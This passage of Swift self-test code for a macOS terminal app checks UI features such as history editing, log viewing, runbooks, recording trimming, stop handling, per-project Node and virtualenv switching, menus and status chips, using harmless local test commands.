        let ow = OutputWatchManager.shared.add(command: "cat counter.txt", cwd: dir, env: s.env, minutes: 60)
        ok = await wait(6) { OutputWatchManager.shared.watches.first { $0.id == ow.id }?.runs == 1 }
        try? "two".write(toFile: dir + "/counter.txt", atomically: true, encoding: .utf8)
        var event: OutputWatch.Event?
        OutputWatchManager.shared.run(ow.id) { event = $0 }
        _ = await wait(6) { event != nil }
        check("a watched command notices changed output", ok && event == .changed, "\(String(describing: event))")
        wc.sidebar.refresh(for: pane)
        ok = await wait(4) { wc.sidebar.sectionTitles.contains { $0.hasPrefix("WATCHING") } }
        check("watched commands show in the sidebar", ok)
        OutputWatchManager.shared.remove(ow.id)

        // Running on several hosts (a local stand-in for ssh).
        let mh = MultiHostWindowController.shared
        mh.argvOverride = { host, _ in ["/bin/sh", "-c", host == "st-bad" ? "echo broken; exit 2" : "echo hello-\(host)"] }
        mh.show()
        mh.setChecked(["st-a", "st-bad"])
        var mhDone = false
        mh.run("uptime", on: ["st-a", "st-bad"]) { mhDone = true }
        _ = await wait(8) { mhDone }
        let mhSummary = MultiHost.summary(Array(mh.results.values))
        check("one command runs on several hosts, failures first", mhDone && mhSummary == "1 ok · 1 failed" && mh.order.first == "st-bad", mhSummary)
        mh.argvOverride = nil
        mh.close()

        // AI ghost text from a local model (answered by the test).
        CommandEditor.aiTransportForTests = { _ in (200, Data(#"{"response":"echo anser-ai-ghost-ok"}"#.utf8)) }
        SettingsWindowController.setValue(["aiCompletions"], true)
        SettingsWindowController.setValue(["aiProvider"], "ollama")
        _ = await wait(5) { Services.shared.config.aiCompletions && Services.shared.config.aiProvider == "ollama" }
        pane.editor.setTextForTests("echo anser-ai-gh")
        ok = await wait(5) { pane.editor.ghostSuffix == "ost-ok" }
        check("a local AI model fills the gray text when history has none", ok, pane.editor.ghostSuffix)
        pane.editor.setTextForTests("")
        SettingsWindowController.setValue(["aiCompletions"], nil)
        SettingsWindowController.setValue(["aiProvider"], nil)
        CommandEditor.aiTransportForTests = nil

        // History: Recently Deleted, restore, weekly clean-up.
        let hpath = dir + "/h.sqlite"
        let hs = HistoryStore(path: hpath)
        hs.recordStart(command: "git status --short", cwd: tmp, session: "st")
        let typo = hs.recordStart(command: "gti status", cwd: tmp, session: "st")
        hs.recordFinish(id: typo, exitCode: 127, duration: 0)
        let he = HistoryEditorWindowController.shared
        he.storeOverride = hs
        he.show(for: pane)
        _ = await wait(6) { he.all.count == 2 }
        he.delete(["gti status"])
        he.setFilterForTests(.trash)
        let trashShown: Int = he.shown.count
        check("deleted commands wait in Recently Deleted", trashShown == 1 && hs.stats(for: "gti status") == nil)
        he.restore(["gti status"])
        ok = await wait(6) { hs.stats(for: "gti status") != nil }
        check("a deleted command can be restored", ok)
        he.setFilterForTests(.all)
        // Details, fixing a command in place, saving to the notebook.
        he.select(where: { $0.c.command == "git status --short" }, add: false)
        he.updateDetails()
        let detailText: String = he.detailsText
        check("the history editor shows a command's runs", detailText.contains("git status --short") && detailText.contains("1 run"), String(detailText.prefix(120)))
        let savedN: Int = NotebookSaver.add([(command: "git status --short", title: "St short status")], group: "St from history")
        let nb = (try? Notebook.load(from: NotebookWindow.fileURL)) ?? Notebook()
        let savedTitle: String? = nb.groups.first { $0.name == "St from history" }?.entries.first?.displayTitle
        check("a history command saves to the notebook", savedN == 1 && savedTitle == "St short status", "\(savedN) \(savedTitle ?? "none")")
        check("saving it again is skipped", NotebookSaver.add([(command: "git status --short", title: "")], group: "General") == 0)
        he.rename("git status --short", to: "git status -sb")
        ok = await wait(6) { he.all.contains { $0.c.command == "git status -sb" } }
        check("a command can be edited in history", ok && hs.stats(for: "git status --short") == nil)
        he.setFilterForTests(.folder)
        let folderRows: Int = he.shown.count
        check("the folder filter shows commands used here", folderRows == 0, "pane is in \(PathDisplay.short(s.cwd)), history in \(PathDisplay.short(tmp)): \(folderRows)")
        he.setFilterForTests(.all)
        let moved = HistoryAutoClean.runIfDue(store: hs, force: true)
        check("the weekly clean-up moves typos to Recently Deleted", moved == 1 && hs.trashed().map(\.command) == ["gti status"], "\(moved)")
        he.close()
        he.storeOverride = nil

        // Aliases: import from the shell, with groups.
        let imported = AliasesWindowController.shared.importFromShell(["anserimp": "echo imported-anser-selftest"])
        let importedGroup: String? = AliasManager.load()["anserimp"]?.group
        check("shell aliases import into a group", imported == 1 && importedGroup == "Imported")
        var book = AliasManager.load()
        book.remove("anserimp")
        AliasManager.save(book)

        // Log viewer: highlights, saved filters, export.
        LogViewerPrefs.fileURL = URL(fileURLWithPath: dir + "/log-viewer.json")
        pane.run("printf '%s\\n' 'INFO req-42 start' 'ERROR req-42 failed' 'INFO other' # anser-selftest")
        _ = await wait(6) { s.atPrompt && s.blocks.last?.command.contains("req-42") == true }
        await sleep(0.6)
        pane.openLogViewer()
        if let lv = LogViewerWindowController.forTests(pane) {
            lv.poll()
            lv.setHighlightForTests("req-42")
            check("the log viewer highlights words", lv.highlightCount == 2, "\(lv.highlightCount)")
            lv.setFilterForTests(level: 3, search: "")
            lv.saveFilter(named: "St errors")
            check("a log filter can be saved", LogViewerPrefs.load().filters.map(\.name) == ["St errors"])
            check("the shown log lines export", lv.exportText.contains("ERROR req-42 failed") && !lv.exportText.contains("INFO other"))
            lv.close()
        } else {
            check("the log viewer opens", false)
        }

        // Watching only some files.
        pane.run("echo pat-ran # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("pat-ran") == true }
        pane.startWatching(command: "echo pat-ran # anser-selftest", cwd: s.cwd, patterns: ["*.py"])
        await sleep(0.8)
        try? "x".write(toFile: dir + "/README.md", atomically: true, encoding: .utf8)
        await sleep(1.5)
        let runsAfterMD: Int = pane.fileWatch?.runs ?? -1
        try? "x".write(toFile: dir + "/app.py", atomically: true, encoding: .utf8)
        ok = await wait(8) { pane.fileWatch?.runs == 1 }
        check("watch patterns: only matching files re-run", runsAfterMD == 0 && ok, "md=\(runsAfterMD) py=\(pane.fileWatch?.runs ?? -1)")
        pane.stopWatching()
        _ = await wait(5) { s.atPrompt }

        // Editing a runbook in its window.
        try? fm.createDirectory(atPath: dir + "/.git", withIntermediateDirectories: true)
        try? fm.createDirectory(atPath: dir + "/.anser/runbooks", withIntermediateDirectories: true)
        try? "# Ed\n\n```sh\necho one # anser-selftest\n```\n".write(toFile: dir + "/.anser/runbooks/ed.md", atomically: true, encoding: .utf8)
        FileTrust.testDefaults = ScratchDefaults.make("anser-selftest-trust2")
        if let rb = Runbook.load(cwd: dir).first {
            FileTrust.runbooks.trust(rb)
            let rw = RunbookWindowController.show(rb, pane: pane)
            rw?.save("# Ed\n\n```sh\necho one # anser-selftest\n```\n\n```sh\necho two # anser-selftest\n```\n")
            let stepCount: Int = rw?.runbook.steps.count ?? 0
            let stillTrusted: Bool = rw.map { FileTrust.runbooks.isTrusted($0.runbook) } ?? false
            check("a runbook can be edited in its window", stepCount == 2 && stillTrusted)
            rw?.close()
        }
        FileTrust.testDefaults = nil
        ScratchDefaults.discard("anser-selftest-trust2")

        // Trimming a recording.
        pane.startRecording()
        pane.run("echo trim-a # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("trim-a") == true }
        await sleep(1.2)
        pane.run("echo trim-b # anser-selftest")
        _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("trim-b") == true }
        await sleep(0.5)
        _ = pane.stopRecording()
        if let rw = ReplayWindowController.forTests() {
            let full = rw.original.duration
            rw.setTrimForTests(start: 0, end: full / 2)
            let trimmed: Double = rw.recording.duration
            check("a recording can be trimmed", trimmed <= full / 2 + 0.01 && trimmed > 0, "full=\(full) trimmed=\(trimmed)")
            rw.close()
        }

        // Port forwarding helpers (a real forward needs an ssh server).
        check("forwarding finds a free local port", PaneView.freeLocalPort(near: 47100).map { $0 >= 47100 } == true)
        pane.run("cd \(ShellLexer.escape(tmp)) # anser-selftest")
        _ = await wait(5) { s.atPrompt }
        _ = ok
    }

    @MainActor
    private static func savedAndInsightsChecks(_ pane: PaneView, _ wc: TerminalWindowController, tmp: String) async {
        // Saved things live in one place: the right panel. The sidebar only links to it.
        let panelWasOpen = wc.notebookPanelVisible
        if panelWasOpen { wc.toggleNotebookPanel() }
        wc.sidebar.refresh(for: pane)
        var ok = await wait(4) { wc.sidebar.savedRowText != nil }
        let titles = wc.sidebar.sectionTitles
        let dupes = titles.filter { $0.hasPrefix("NOTEBOOK") || $0.hasPrefix("WORKFLOWS") || $0.hasPrefix("RUNBOOKS") }
        check("the sidebar doesn't repeat the Saved panel", ok && dupes.isEmpty, (wc.sidebar.savedRowText ?? "no link") + " · " + titles.joined(separator: ", "))
        wc.toggleNotebookPanel()
        ok = await wait(4) { wc.sidebar.savedRowText == nil }
        check("the sidebar's Saved link goes away while the panel is open", ok)
        if !panelWasOpen { wc.toggleNotebookPanel() }

        // History Editor side panel.
        let dir = NSTemporaryDirectory() + "anser-selftest-insights-\(UUID().uuidString)"
        try? FileManager.default.createDirectory(atPath: dir, withIntermediateDirectories: true)
        let hs = HistoryStore(path: dir + "/h.sqlite")
        for i in 0..<5 {
            let id = hs.recordStart(command: "make build", cwd: tmp, session: "st", branch: "main", at: Date().addingTimeInterval(Double(-i * 3600)))
            hs.recordFinish(id: id, exitCode: i == 0 ? 2 : 0, duration: 3)
        }
        let typo = hs.recordStart(command: "gti status", cwd: tmp, session: "st")
        hs.recordFinish(id: typo, exitCode: 127, duration: 0)
        hs.recordStart(command: "pwd", cwd: tmp, session: "st")
        let he = HistoryEditorWindowController.shared
        he.storeOverride = hs
        he.show(for: pane)
        ok = await wait(8) { he.all.count == 3 }
        he.updateDetails()
        let overview: String = he.insights.textForTests
        check("with nothing selected the side panel gives an overview",
              ok && overview.contains("Most used") && overview.contains("make build 5") && overview.contains("7 runs") && overview.contains("Tidy up"),
              overview.replacingOccurrences(of: "\n", with: " | ").prefix(220).description)
        he.insights.press("Show Mistakes")
        ok = await wait(3) { he.shown.map(\.c.command) == ["gti status"] }
        check("Tidy up's Show buttons filter the list", ok, he.shown.map(\.c.command).joined(separator: ", "))
        he.focus(command: "make build")
        let one: String = he.insights.textForTests
        check("one command shows its track record", one.contains("runs 5") && one.contains("worked 80%") && one.contains("main 5") && he.insights.buttonTitles.contains("Run"),
              one.replacingOccurrences(of: "\n", with: " | ").prefix(220).description)
        he.focus(command: "gti status")
        check("a typo offers its fix", he.insights.textForTests.contains("Probably meant “git status”"))
        he.insights.press("Fix Typo")
        ok = await wait(6) { he.all.contains { $0.c.command == "git status" } }
        check("Fix Typo corrects the command in history", ok && hs.stats(for: "gti status") == nil)
        he.select(where: { _ in true }, add: false)
        he.updateDetails()
        let many: String = he.insights.textForTests
        check("several selected shows a breakdown", many.contains("3 selected") && many.contains("Breakdown") && he.insights.buttonTitles.contains("Delete 3…"),
              many.replacingOccurrences(of: "\n", with: " | ").prefix(200).description)
        he.focus(command: "make build")
        await sleep(0.6)
        let splits: [NSSplitView] = he.window?.contentView.map { allSubviews($0).compactMap { $0 as? NSSplitView } } ?? []
        let gaps: [String] = splits.compactMap { sp in
            let used = sp.arrangedSubviews.reduce(CGFloat(0)) { $0 + (sp.isVertical ? $1.frame.width : $1.frame.height) } + sp.dividerThickness
            let size = sp.isVertical ? sp.bounds.width : sp.bounds.height
            return used < size - 4 ? "\(Int(used)) of \(Int(size))" : nil
        }
        let listFrame = he.window?.contentView.flatMap { allSubviews($0).first { $0 is HistoryTable }?.enclosingScrollView?.frame }
        check("the History Editor fills its window, the list at full height beside the inspector",
              splits.count == 1 && gaps.isEmpty && splits.first?.isVertical == true && (listFrame?.height ?? 0) > 400,
              "\(splits.count) splits; list \(listFrame.map { "\(Int($0.width))×\(Int($0.height))" } ?? "none"); gaps: " + gaps.joined(separator: ", "))
        let oneCmd: String = he.insights.textForTests
        check("the inspector puts actions first and lists recent runs",
              he.insights.buttonTitles.contains("Put in Editor") && oneCmd.contains("Last output") == false && oneCmd.contains("failed ") && oneCmd.contains("5 runs"),
              oneCmd.replacingOccurrences(of: "\n", with: " | ").prefix(220).description)
        check("filter menu shows counts", he.filterTitlesForTests.contains("Mistakes and typos (0)") && he.filterTitlesForTests.contains("Basic commands (ls, pwd…) (1)"),
              he.filterTitlesForTests.joined(separator: ", ") + " · mistakes: " + he.all.filter { $0.issue?.isMistake == true }.map { "\($0.c.command)=\($0.issue!.label) exit \($0.c.lastExit.map(String.init) ?? "nil")" }.joined(separator: ", "))
        if let content = he.window?.contentView { content.display(); snapView(content, "history-editor") }
        if let n = he.window?.windowNumber {
            let shot = Process()
            shot.executableURL = URL(fileURLWithPath: "/usr/sbin/screencapture")
            shot.arguments = ["-x", "-o", "-l\(n)", shotDir + "/history-editor-window.png"]
            try? shot.run()
            shot.waitUntilExit()
        }
        he.close()
        he.storeOverride = nil
        try? FileManager.default.removeItem(atPath: dir)
    }

    @MainActor
    private static func fileEditorChecks(_ pane: PaneView) async {
        let folder = FileManager.default.temporaryDirectory.appendingPathComponent("anser-editor-\(UUID())")
        defer { try? FileManager.default.removeItem(at: folder) }
        let file = folder.appendingPathComponent("a file.swift")
        do {
            try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
            try Data().write(to: file)
        } catch {
            check("editor fixtures created", false, error.localizedDescription)
            return
        }

        FileActions.openInEditor(PathLink(path: file.path, line: 7, column: 3), pane: pane, editor: "code")
        check("editor launch preserves a file path, line and column",
              pane.lastOpenedArgv == ["code", "-g", file.path + ":7:3"])
        FileActions.openInEditor(PathLink(path: folder.path), pane: pane, editor: "code")
        check("editor opens a folder without file navigation flags", pane.lastOpenedArgv == ["code", folder.path])
        FileActions.openInEditor(PathLink(path: file.path, line: 7), pane: pane, editor: "nvim")
        check("terminal editor receives the requested line", pane.lastOpenedArgv == ["nvim", "+7", file.path])
        FileActions.openInEditor(PathLink(path: folder.appendingPathComponent("missing.swift").path), pane: pane, editor: "code")
        let hasFailureSheet = await wait(2) { pane.window?.attachedSheet != nil }
        check("missing item offers editor recovery", hasFailureSheet)
        if let sheet = pane.window?.attachedSheet { pane.window?.endSheet(sheet, returnCode: .alertThirdButtonReturn) }
        _ = await wait(2) { pane.window?.attachedSheet == nil }
        FileActions.chooseEditor(for: PathLink(path: file.path, line: 7, column: 3), pane: pane)
        let hasChooser = await wait(2) { pane.window?.attachedSheet != nil }
        check("Open With presents an editor chooser", hasChooser)
        if let sheet = pane.window?.attachedSheet { pane.window?.endSheet(sheet, returnCode: .alertSecondButtonReturn) }
    }

    /// A command that opens a pager gets the window; Stop ends pagers and, on a second click, programs that ignore ⌃C.
    @MainActor
    private static func stopChecks(_ pane: PaneView) async {
        let s = pane.session
        _ = await wait(5) { s.atPrompt }
        pane.run("seq 1 500 | less # anser-selftest")
        var ok = await wait(6) { pane.fullscreenProgram && pane.fullscreenDetected }
        check("a pager opened by a command gets the whole window", ok, "full=\(pane.fullscreenProgram) job=\(pane.foregroundJob?.names.joined(separator: ",") ?? "none")")
        pane.stopRunning()
        ok = await wait(5) { s.atPrompt && !pane.fullscreenProgram }
        check("Stop ends a pager", ok)
        pane.run("sh -c 'trap \"\" INT; sleep 40' # anser-selftest")
        _ = await wait(5) { !s.atPrompt && pane.foregroundJob != nil }
        pane.stopRunning()
        check("Stop shows pending feedback and prevents a second click",
              pane.stopButton.title == "Stopping…" && !pane.stopButton.isEnabled)
        await sleep(2.0)
        let stillRunning = !s.atPrompt
        check("a program ignoring ⌃C offers Force Stop", stillRunning && pane.stopButton.title.contains("Force Stop"), pane.stopButton.title)
        pane.stopRunning()
        ok = await wait(5) { s.atPrompt }
        check("Force Stop ends it", ok && pane.stopButton.title == "Stop", pane.stopButton.title)
    }

    /// Closing several busy tabs at once mustn't freeze: their output threads
    /// still post messages (titles here) while the app waits for them to stop.
    @MainActor
    private static func closeBusyTabsCheck(_ pane: PaneView, _ wc: TerminalWindowController, tmp: String) async {
        var busy: [PaneView] = []
        for _ in 0..<6 {
            wc.addTab(cwd: tmp)
            guard let p = wc.focusedPane, p !== pane else { continue }
            _ = await wait(10) { p.session.atPrompt }
            p.run(#"while :; do printf '\e]2;anser-selftest %s\a' $RANDOM; done"#)
            busy.append(p)
        }
        _ = await wait(5) { busy.allSatisfy { $0.session.running != nil } }
        await sleep(0.5)
        let started = Date()
        for p in busy { wc.close(p) }
        let secs = Date().timeIntervalSince(started)
        check("closing six tabs that flood their titles doesn't freeze", busy.count == 6 && secs < 5, String(format: "%d tabs in %.2fs", busy.count, secs))
        note("close steps: " + PaneView.closeTimingsForTest.suffix(6).joined(separator: " | "))
        // And their shells really end (one left printing would keep the helper busy for good).
        let ids = Set(busy.map(\.session.id))
        var left: Set<String> = []
        var ended = false
        for _ in 0..<16 {
            left = await Task.detached { SessionHost.shared.liveIDs() }.value.intersection(ids)
            if left.isEmpty { ended = true; break }
            await sleep(0.5)
        }
        check("closing busy tabs ends their shells", ended, "\(left.count) of \(ids.count) still running")
    }

    /// Each project's Node version and virtualenv, the pip fix, and the pre-started shell for new tabs.
    @MainActor
    private static func runtimeChecks(_ pane: PaneView, _ wc: TerminalWindowController, tmp: String) async {
        let s = pane.session
        let fm = FileManager.default
        func write(_ path: String, _ text: String, exec: Bool = false) {
            try? fm.createDirectory(atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
            fm.createFile(atPath: path, contents: Data(text.utf8), attributes: [.posixPermissions: exec ? 0o755 : 0o644])
        }
        func cd(_ dir: String) async -> Bool {
            pane.run("cd \(ShellLexer.escape(dir)) # anser-selftest")
            return await wait(10) { s.atPrompt && s.cwd == dir }
        }
        // Fake nvm versions: 20.1.0 and 22.3.0 (the newest is the default).
        let nvm = tmp + "/fake-nvm"
        try? fm.removeItem(atPath: nvm)
        for v in ["20.1.0", "22.3.0"] { write("\(nvm)/versions/node/v\(v)/bin/node", "#!/bin/sh\necho v\(v)\n", exec: true) }
        PaneView.nodeFoldersForTest = [nvm + "/versions/node"]
        defer { PaneView.nodeFoldersForTest = nil }
        let bin20 = "\(nvm)/versions/node/v20.1.0/bin", bin22 = "\(nvm)/versions/node/v22.3.0/bin"

        let pinned = tmp + "/node-pinned"
        write(pinned + "/.nvmrc", "20\n")
        var ok = await cd(pinned)
        ok = await wait(8) { s.env.path.first == bin20 } && ok
        pane.refreshBar()
        check("cd into a project with .nvmrc puts its Node first on PATH", ok && pane.nodeChip.text == "node 20.1",
              "\(s.env.path.first ?? "-") chip=\(pane.nodeChip.text)")
        ok = await cd(tmp)
        ok = await wait(8) { s.env.path.first == bin22 } && ok
        pane.refreshBar()
        check("leaving the project switches back to the default Node", ok && pane.nodeChip.text.isEmpty, s.env.path.first ?? "-")
        let newer = tmp + "/node-newer"
        write(newer + "/package.json", #"{"name":"x","engines":{"node":">=30"}}"#)
        ok = await cd(newer)
        pane.refreshBar()
        check("a project needing an uninstalled Node offers to install it", ok && pane.nodeChip.text.contains("Needs Node 30"), pane.nodeChip.text)

        // A project's virtualenv: activated on the way in, deactivated on the way out.
        let py = tmp + "/py-proj"
        write(py + "/.venv/bin/activate", "export VIRTUAL_ENV=\(ShellLexer.escape(py + "/.venv"))\ndeactivate() { unset VIRTUAL_ENV; unset -f deactivate; }\n")
        ok = await cd(py)
        ok = await wait(8) { s.cloudVars.virtualEnv == py + "/.venv" } && ok
        check("cd into a project activates its .venv", ok, s.cloudVars.virtualEnv ?? "none")
        ok = await cd(tmp)
        ok = await wait(8) { (s.cloudVars.virtualEnv ?? "").isEmpty } && ok
        check("leaving the project deactivates the .venv Anser activated", ok, s.cloudVars.virtualEnv ?? "none")
        let fix = pane.pipFix(for: "pip install requests", exitCode: 1) ?? "-"
        check("failed pip install without a virtualenv offers a .venv", fix.hasSuffix("source .venv/bin/activate && pip install requests")
              && pane.pipFix(for: "pip install --user requests", exitCode: 1) == nil && pane.pipFix(for: "pip install requests", exitCode: 0) == nil, fix)

        // A new tab takes the shell started ahead of time, moved to its folder.
        PanePool.enabledInSelfTest = true
        PanePool.shared.scheduleRefill(after: 0)
        ok = await wait(20) { PanePool.shared.isReady }
        let spare = PanePool.shared.spareForTest
        let target = tmp + "/prewarm-dir"
        try? fm.createDirectory(atPath: target, withIntermediateDirectories: true)
        wc.addTab(cwd: target)
        let tabPane = AppDelegate.shared.allPanes.first { $0 === spare }
        if let tabPane {
            tabPane.run("true # anser-selftest")
            ok = await wait(10) { tabPane.session.atPrompt && tabPane.session.blocks.last?.command.contains("anser-selftest") == true } && ok
        }
        check("a new tab uses the pre-started shell, in the new tab's folder", ok && tabPane != nil && tabPane?.session.cwd == target,
              tabPane?.session.cwd ?? "not used")
        PanePool.enabledInSelfTest = false
        PanePool.shared.discard()
        if let tabPane { wc.close(tabPane) }
        try? fm.removeItem(atPath: nvm)
    }

    /// The product UX review: one search, Notebook + workflows, Library tabs, menus, settings pages.
    @MainActor
    private static func uxReviewChecks(_ pane: PaneView, _ wc: TerminalWindowController, tmp: String) async {
        func openPicker() -> PickerPanel? { NSApp.windows.compactMap { $0 as? PickerPanel }.first { $0.isVisible } }
        func closePickers() { NSApp.windows.compactMap { $0 as? PickerPanel }.forEach { $0.close() } }
        let s = pane.session

        // One search: every scope in one window; ⌘B and ⇧⌘F open it on their scope.
        wc.showHistorySearch(for: pane)
        var ok = await wait(3) { openPicker() != nil }
        check("one search window has every scope", ok && openPicker()?.scopeTitles == SearchScope.allCases.map(\.title), openPicker()?.scopeTitles.joined(separator: ", ") ?? "none")
        closePickers()
        wc.showBlocks(for: pane)
        ok = await wait(3) { openPicker()?.scopeIndex == SearchScope.tab.rawValue }
        check("⌘B opens Search on This tab", ok)
        closePickers()
        wc.showSearchAllTabs(for: pane)
        ok = await wait(3) { openPicker()?.scopeIndex == SearchScope.allTabs.rawValue }
        check("⇧⌘F opens Search on All tabs", ok)
        closePickers()

        // Saved scope and Run from Notebook: notebook entries and workflows together.
        let savedURL = NotebookWindow.fileURL
        let nbFile = NSTemporaryDirectory() + "anser-selftest-nb-\(UUID().uuidString).json"
        var nb = Notebook(groups: [.init(name: "General")])
        _ = nb.add(.init(title: "Deploy the docs", command: "echo docs-anser-selftest"))
        try? nb.save(to: URL(fileURLWithPath: nbFile))
        NotebookWindow.fileURL = URL(fileURLWithPath: nbFile)
        wc.showSearch(for: pane, scope: .saved)
        ok = await wait(3) { openPicker()?.itemTitles.contains("Deploy the docs") == true }
        check("Search → Saved finds notebook entries", ok, openPicker()?.itemTitles.prefix(4).joined(separator: " | ") ?? "none")
        closePickers()
        wc.showWorkflows(for: pane)
        ok = await wait(3) { openPicker()?.itemTitles.contains("Deploy the docs") == true }
        check("Run from Notebook lists notebook entries with workflows", ok && openPicker()?.pickerTitle == "Run from Notebook", openPicker()?.itemTitles.prefix(4).joined(separator: " | ") ?? "none")
        closePickers()
        LibraryWindowController.shared.show(for: pane, section: .notebook)
        ok = await wait(3) { LibraryWindowController.shared.items.contains { $0.title == "Deploy the docs" } }
        let libraryHasNoWorkflowSection = !LibraryWindowController.Section.allCases.map(\.title).contains("Workflows")
        check("the Library's Notebook holds workflows too (no separate section)", ok && libraryHasNoWorkflowSection)

        // Managing opens as Library tabs, not separate windows.
        AliasesWindowController.shared.show(for: pane)
        ok = await wait(3) { LibraryTabs.isHosted(AliasesWindowController.shared.window) }
        check("Aliases opens as a tab of the Library", ok)
        LibraryWindowController.shared.show(for: pane)
        check("Library search sits below the native tabs", LibraryWindowController.shared.searchIsBelowWindowTabs)
        SecretsWindowController.shared.show()
        ok = await wait(3) { LibraryTabs.isHosted(SecretsWindowController.shared.window) }
        check("Secrets opens as a tab of the Library", ok)
        SecretsWindowController.shared.close()
        AliasesWindowController.shared.close()
        LibraryWindowController.shared.close()
        NotebookWindow.fileURL = savedURL
        try? FileManager.default.removeItem(atPath: nbFile)

        // Menus: old shortcut kept working, Welcome Tips folded into the tour.
        let output = NSApp.mainMenu?.items.first { $0.submenu?.title == "Output" }?.submenu
        let legacy = output?.items.first { $0.isHidden && $0.keyEquivalent == "l" && $0.keyEquivalentModifierMask == [.command, .option] }
        check("Filter Output keeps its old ⌥⌘L shortcut, hidden", legacy?.allowsKeyEquivalentWhenHidden == true)
        let help = NSApp.mainMenu?.items.first { $0.submenu?.title == "Help" }?.submenu?.items.map(\.title) ?? []
        check("Help has the tour and no separate Welcome Tips", help.contains("Take the Tour") && !help.contains("Show Welcome Tips"))
        let goItems = NSApp.mainMenu?.items.first { $0.submenu?.title == "Go" }?.submenu?.items ?? []
        let doubled = zip(goItems, goItems.dropFirst()).contains { $0.isSeparatorItem && $1.isSeparatorItem }
        check("the Go menu has no doubled separators", !doubled && !goItems.isEmpty)

        // Settings: Behavior split by purpose; config-only options have controls.
        SettingsWindowController.shared.show(section: "Sessions & Windows")
        let sessionsHit = SettingsWindowController.shared.searchHits("quick terminal height")
        let helpersHit = SettingsWindowController.shared.searchHits("open files and folders")
        check("Settings has pages by purpose with the config-only options",
              SettingsWindowController.shared.selectedSectionName == "Sessions & Windows" && sessionsHit.first?.section == "Sessions & Windows"
                && helpersHit.first?.section == "Suggestions & Helpers",
              (sessionsHit + helpersHit).map(\.section).joined(separator: ", "))
        SettingsWindowController.shared.close()

        // Hover strip: four actions and "…" with the rest.
        pane.run("echo strip-anser-selftest")
        _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("strip-anser") == true }
        pane.blocksOverlay.refresh()
        if let good = pane.blocksOverlay.blocks.last(where: { !$0.running && $0.info?.exitCode == 0 }) {
            pane.blocksOverlay.hover(at: NSPoint(x: 40, y: good.top + 4))
            let more = pane.blocksOverlay.moreMenuTitles
            pane.blocksOverlay.hover(at: nil)
            check("the hover strip's … holds the other actions", more.contains("Open Output in a Window") && more.contains("Compare with Previous Run"), more.prefix(5).joined(separator: " | "))
        }

        // History Editor: a filtered list offers Select All; the chart has a spoken summary.
        let dir = NSTemporaryDirectory() + "anser-selftest-ux-\(UUID().uuidString)"
        try? FileManager.default.createDirectory(atPath: dir, withIntermediateDirectories: true)
        let hs = HistoryStore(path: dir + "/h.sqlite")
        for c in ["gti status", "dokcer ps"] { let id = hs.recordStart(command: c, cwd: tmp, session: "st"); hs.recordFinish(id: id, exitCode: 127, duration: 0) }
        let okRun = hs.recordStart(command: "make", cwd: tmp, session: "st")
        hs.recordFinish(id: okRun, exitCode: 0, duration: 1)
        let he = HistoryEditorWindowController.shared
        he.storeOverride = hs
        he.show(for: pane)
        ok = await wait(8) { he.all.count == 3 }
        check("History opens as a tab of the Library", LibraryTabs.isHosted(he.window))
        he.showFilter(.all)
        he.select(where: { _ in false }, add: false)
        he.updateDetails()
        check("the activity chart has a spoken summary", he.insights.chartAccessibilityLabels.first?.contains("runs") == true,
              he.insights.chartAccessibilityLabels.first ?? String(he.insights.textForTests.replacingOccurrences(of: "\n", with: " | ").prefix(160)))
        he.showFilter(.mistakes)
        _ = await wait(3) { he.shown.count == 2 }
        he.insights.press("Select All")
        ok = await wait(3) { he.selectedCommands.count == 2 }
        check("a filtered list offers Select All", ok, he.selectedCommands.joined(separator: ", "))
        he.close()
        he.storeOverride = nil
        LibraryWindowController.shared.close()
        try? FileManager.default.removeItem(atPath: dir)
    }

    @MainActor
    private static func uiChecks(_ pane: PaneView, _ wc: TerminalWindowController, live: String, tmp: String) async {
        let s = pane.session
        var ok = false
        pane.run("echo ui-menu-anser-selftest")
        _ = await wait(5) { s.atPrompt && s.blocks.last?.command.contains("ui-menu") == true }
        await sleep(0.5)

        // Right-click a command: every action in one menu.
        if let last = s.blocks.last {
            let titles = BlocksOverlayView.commandMenuItems(for: last, blockIndex: s.blocks.count - 1, markIndex: 1, pane: pane).map(\.title)
            let wanted = ["Run Again", "Copy Output", "Save to Notebook…", "Make an Alias…", "Watch Its Output…", "Show in History Editor", "Share…"]
            let missing = wanted.filter { !titles.contains($0) }
            check("right-clicking a command lists every action", missing.isEmpty, "missing: " + missing.joined(separator: ", "))
        }
        pane.blocksOverlay.refresh()
        if let b = pane.blocksOverlay.blocks.first(where: { !$0.running && $0.info != nil }) {
            let menuTitles = pane.surfaceView.contextMenu(at: NSPoint(x: 20, y: (b.top + b.bottom) / 2)).items.map(\.title)
            check("the terminal's right-click menu starts with the command's actions", menuTitles.contains("Save to Notebook…") && menuTitles.contains("Split"),
                  menuTitles.prefix(6).joined(separator: " | "))
        } else {
            check("the terminal's right-click menu starts with the command's actions", false, "no command blocks")
        }

        // A calmer status row: meaning-based colors, at most a few chips, suggestions fade.
        PaneView.fadeAfter = 0.6
        pane.aliasTip = ("echo something long enough", "esl", false)
        pane.fixHint = ("make", ["npm install"])
        pane.afterSteps = [.notify]
        pane.testReport = (TestFailures.Report(runner: .pytest, failures: [.init(name: "test_x")]), "pytest", s.cwd)
        pane.envOffer = ProjectEnv.Found(root: s.cwd, dotenvFiles: [".env"])
        pane.refreshBar()
        pane.layoutSubtreeIfNeeded()
        let extras = [pane.aliasChip, pane.hintChip, pane.afterChip, pane.testsChip, pane.envChip, pane.statusChip, pane.fixChip, pane.explainChip].filter { !$0.isHidden }.count
        check("suggestion chips share one color", pane.aliasChip.role == .suggestion && pane.hintChip.textColorForTests == ChipRole.suggestion.color(pane.theme))
        check("the status row shows a few chips and a +N for the rest", extras <= PaneView.maxExtraChips && pane.moreChip.text.hasPrefix("+") && !pane.moreChip.isHidden,
              "extras=\(extras) more=\(pane.moreChip.text)")
        check("the +N chip opens the rest", (pane.overflowStatusMenu()?.items.count ?? 0) >= 1)
        await sleep(1.0)
        pane.layoutSubtreeIfNeeded()
        let fadedNow = pane.suggestionChips.filter { !$0.isHidden }.contains { $0.faded }
        check("suggestions fade after a while", fadedNow)
        PaneView.fadeAfter = 20
        pane.aliasTip = nil; pane.fixHint = nil; pane.afterSteps = []; pane.testReport = nil; pane.envOffer = nil
        pane.refreshBar()
